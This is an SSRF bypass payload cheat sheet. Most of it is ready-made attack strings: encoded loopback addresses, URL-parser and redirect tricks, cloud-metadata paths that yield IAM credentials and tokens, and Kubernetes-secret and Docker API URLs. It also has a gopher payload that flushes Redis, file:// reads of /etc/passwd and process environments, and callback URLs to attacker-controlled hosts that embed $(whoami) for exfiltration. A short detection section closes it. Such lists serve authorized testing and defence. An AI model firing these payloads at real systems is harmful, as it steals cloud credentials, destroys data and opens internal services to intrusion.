# 🌐 SSRF Bypasses — Server-Side Request Forgery Arsenal

Techniques to bypass internal IP filters and access restricted endpoints (cloud metadata, internal APIs). Designed to be clean and descriptive without raw execution.

## Basic (Start Here)

1. **Standard localhost probes** — `http://127.0.0.1:80` or `http://localhost:80` — The initial tests to verify if the server will fetch requests directed to its own loopback interface.

2. **Decimal IP representation** — `http://2130706433/` — Bypasses string-matching filters looking for "127" or "localhost". `2130706433` is the decimal equivalent of `127.0.0.1`.

3. **Hexadecimal IP representation** — `http://0x7f000001/` — Converting the IP components into hex. Browsers and OS networking stacks automatically resolve this back to `127.0.0.1`.

4. **Octal IP representation** — `http://017700000001/` or `http://0177.0.0.1/` — Standard IP parser parsing rules interpret numbers with leading zeros as octal numbers.

5. **Mixed notation** — `http://0x7f.0.0.1/` — Mixing hex, decimal, and octal elements in the target IP components to confuse naive regex parsers.

6. **IPv6 loopback** — `http://[::1]/` or `http://[0:0:0:0:0:0:0:1]/` — If the backend environment has IPv6 enabled, standard IPv4 blocklists are often bypassed by IPv6 equivalents.

7. **Wildcard DNS services** — `http://127.0.0.1.nip.io` or `http://spoofed.127.0.0.1.sslip.io` — Using free public DNS services that resolve any subdomain to the IP embedded in the hostname.

## WAF Bypass

1. **URL parser differentials** — `http://expected.com@127.0.0.1` — The validation library parses the domain as `expected.com` (using authority validation), while the actual HTTP client fetches from `127.0.0.1`.

2. **Scheme redirection** — `http://evil.com/redirect` returning a `302 Found` with `Location: http://127.0.0.1/` — The validator checks the initial URL (`evil.com`, which is allowed) but the HTTP library follows the redirect to the forbidden destination.

3. **DNS Rebinding** — Registering a domain where the DNS server returns a safe IP (e.g., TTL = 0, first query returns `8.8.8.8`) during check, and returns a local IP (e.g., second query returns `127.0.0.1`) during fetch.

4. **Internal domain names** — `http://localhost.localdomain` or `http://loopback` — Utilizing internal hostnames defined in the local `/etc/hosts` or system resolver configuration.

5. **Cloud Metadata services** — `http://169.254.169.254/latest/meta-data/` — Accessing the cloud link-local address for instance metadata. Works on AWS, GCP, Azure, and OpenStack.

6. **Rare schemes** — `gopher://127.0.0.1:11211/_GET%20/` or `dict://127.0.0.1:11211/` — Utilizing protocols other than HTTP/HTTPS to communicate with internal TCP servers like Memcached or Redis.

7. **Alternative delimiters** — `http://127.0.0.1:80#@google.com` or `http://127.0.0.1:80?@google.com` — Breaking URL parsers that split URLs incorrectly at symbols.

## Advanced

1. **Kubernetes API pivot** — `http://kubernetes.default.svc.cluster.local` or `http://10.96.0.1` — Targeting internal cluster service names within microservices environments.

2. **Gopher protocol smuggling** — `gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a` — URL-encoding raw TCP commands inside a gopher payload to perform actions on unauthenticated internal Redis services.

3. **HTTP/2 Request Smuggling to SSRF** — Sending a smuggled request targeting the loopback interface on a backend proxy, bypassing front-end WAF validation.

4. **SMTP Smuggling via SSRF** — Using `dict://` or `gopher://` to talk to an internal mail server on port 25, sending unauthenticated commands to send spoofed emails.

5. **AWS Instance Metadata Service v2 (IMDSv2) Bypass** — Fetching a token via PUT first, then passing that token in the GET request. Requires the SSRF to support custom headers (or chaining via CRLF injection).

6. **Local file inclusion via SSRF** — `file:///etc/passwd` or `file://C:/Windows/win.ini` — If the HTTP client library supports the `file://` protocol, SSRF escalates to LFI immediately.

7. **Oracle WebLogic SSRF RCE** — Sending request to `http://127.0.0.1:7001/uddiexplorer/` to map internal ports and send serialized payloads to achieve remote code execution.



## Scenario-Based Payloads

### Scenario 1: Cloud Metadata Endpoints
```
# AWS
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/{role-name}

# AWS IMDSv2 (requires token first)
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600
-> Returns token
GET http://169.254.169.254/latest/meta-data/
X-aws-ec2-metadata-token: {token}

# GCP
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
Metadata-Flavor: Google

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
Metadata: true

# DigitalOcean
http://169.254.169.254/metadata/v1.json

# OpenStack
http://169.254.169.254/openstack/

# Alibaba Cloud
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
```

### Scenario 2: Internal Service Discovery
```
# Kubernetes API
http://kubernetes.default.svc.cluster.local/api/v1/namespaces/default/pods
http://kubernetes.default.svc.cluster.local/api/v1/namespaces/kube-system/secrets
http://10.96.0.1/api/v1/namespaces/default/secrets

# Docker
http://localhost:2375/version
http://localhost:2375/containers/json

# Redis (unauthenticated)
gopher://127.0.0.1:6379/_INFO
gopher://127.0.0.1:6379/_CONFIG%20GET%20requirepass

# Elasticsearch
http://localhost:9200/
http://localhost:9200/_cat/indices
http://localhost:9200/_search?q=password

# Memcached
gopher://127.0.0.1:11211/_stats

# MySQL (file read via gopher)
gopher://127.0.0.1:3306/_...

# MongoDB
http://localhost:27017/

# Jenkins (no auth)
http://localhost:8080/script
http://localhost:8080/job/<job>/build

# phpMyAdmin
http://127.0.0.1/phpmyadmin/

# Adminer
http://127.0.0.1/adminer.php

# RabbitMQ
http://localhost:15672/api/queues

# Consul
http://localhost:8500/v1/agent/services
http://localhost:8500/v1/kv/?keys
```

### Scenario 3: Localhost/Loopback Bypasses
```
# Direct
http://127.0.0.1:8080/
http://localhost:80/
http://[::1]:80/

# Decimal
http://2130706433/
http://3232235521/  (192.168.0.1)
http://167772161/   (10.0.0.1)

# Hexadecimal
http://0x7f000001/
http://0x0a000001/  (10.0.0.1)
http://0xc0a80001/  (192.168.0.1)

# Octal
http://0177.0.0.1/
http://0177.00.00.01/

# Mixed
http://0x7f.0.0.1/
http://0x7f.0x00.0x00.0x01/
http://127.0x00000001/
http://0177.0x0.0.1/

# DNS-based resolution
http://127.0.0.1.nip.io/
http://0x7f000001.nip.io/
http://2130706433.nip.io/
http://localhost.spoofed.127.0.0.1.nip.io/
http://1.0.0.127.rbndr.us/
http://127.1.1.1.sslip.io/

# URL parser confusion
http://127.0.0.1#@evil.com/
http://127.0.0.1?@evil.com/
http://evil.com@127.0.0.1/
http://evil.com:password@127.0.0.1/
http://evil.com%2f@127.0.0.1/
http://127.0.0.1\@evil.com/

# Redirect-based
http://evil.com/redirect?url=http://127.0.0.1/
http://evil.com/redirect?url=http://169.254.169.254/
```

### Scenario 4: Protocol Smuggling
```
# file:// protocol
file:///etc/passwd
file:///proc/self/environ
file:///proc/self/fd/0

# dict:// protocol
dict://127.0.0.1:6379/info

# gopher:// protocol
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a

# ftp:// protocol
ftp://anonymous:none@127.0.0.1:21/

# ldap:// protocol
ldap://127.0.0.1:389/

# smb:// protocol
smb://127.0.0.1/admin

# jar:// protocol (Java)
jar:http://evil.com/evil.jar!/
```

### Scenario 5: Blind SSRF Detection Payloads
```
# Burp Collaborator
http://YOUR-COLLABORATOR.oastify.com/

# Interactsh
http://YOUR-INTERACT.sh/o1j2k3

# Webhook.site
http://webhook.site/YOUR-UUID

# DNS-based callback (data exfil up to ~250 chars)
http://DATA.YOUR-COLLABORATOR.oastify.com/

# HTTP callback with path encoding
http://YOUR-SERVER.com/$(whoami)
http://YOUR-SERVER.com/`whoami`
```

## Detection Signatures

- **Input triggers**: Parameters like `url=`, `file=`, `image=`, `src=`, `api=`, `fetch=`, `preview=` indicating the application fetches external assets.
- **Timing analysis**: Differences in response times when calling a live external host vs a non-existent port (e.g., timeout differences).
- **DNS query callback**: Pointing the URL to a controlled DNS server (e.g., Interact.sh) and looking for inbound lookup queries.
- **Error differentials**: Noticeable differences in error responses (e.g., "Connection refused" vs "Host unreachable") when scanning internal ports.
- **HTTP response headers**: Seeing backend web application headers (like `Server: Werkzeug/2.0.1`) that shouldn't be exposed to the public internet.
